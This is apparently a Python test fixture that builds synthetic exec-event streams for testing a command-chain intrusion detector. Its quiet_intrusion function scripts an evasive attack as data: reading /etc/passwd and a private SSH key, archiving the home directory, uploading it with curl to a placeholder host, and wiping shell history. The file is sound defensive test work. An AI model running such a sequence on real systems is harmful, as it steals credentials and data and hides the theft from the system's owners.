"""Build exec event streams for chain tests without audit-log boilerplate."""

from __future__ import annotations

import shlex
from datetime import datetime, timezone

T0 = 1_760_000_000.0


class Host:
    """A tiny host: ``run`` emits the exec event a sensor would report."""

    def __init__(self, engine=None, name: str = "web-01"):
        self.engine = engine
        self.name = name
        self.clock = T0
        self.events: list[tuple[str, dict]] = []

    def run(
        self,
        pid,
        ppid,
        command,
        *,
        after=1.0,
        ses=7,
        uid=1000,
        cwd="/home/dev",
        **extra,
    ):
        self.clock += after
        args = shlex.split(command) if isinstance(command, str) else command
        event = {
            "event_type": "execve",
            "timestamp": datetime.fromtimestamp(
                self.clock, tz=timezone.utc
            ).isoformat(),
            "pid": pid,
            "ppid": ppid,
            "ses": ses,
            "uid": uid,
            "cwd": cwd,
            "comm": args[0].rsplit("/", 1)[-1][:15],
            "exe": args[0] if args[0].startswith("/") else f"/usr/bin/{args[0]}",
            "args": args,
            "hostname": self.name,
            "success": True,
            **extra,
        }
        event_id = f"{int(self.clock * 1000)}-{len(self.events)}"
        self.events.append((event_id, event))
        if self.engine is not None:
            self.engine.ingest(event_id, event)
        return event_id


def quiet_intrusion(host: Host) -> None:
    """Nine commands, none of which the per-event detector flags."""
    host.run(100, 50, "bash")
    host.run(101, 100, "whoami", after=5)
    host.run(102, 100, "uname -a", after=3)
    host.run(103, 100, "ss -tnp", after=4)
    host.run(104, 100, "cat /etc/passwd", after=6)
    host.run(105, 100, "cat /home/dev/.ssh/id_ed25519", after=20)
    host.run(106, 100, "tar czf /var/tmp/b.tgz /home/dev", after=15)
    host.run(107, 100, "curl -T /var/tmp/b.tgz https://files.example/u", after=9)
    host.run(108, 100, "rm -f /home/dev/.bash_history", after=5)
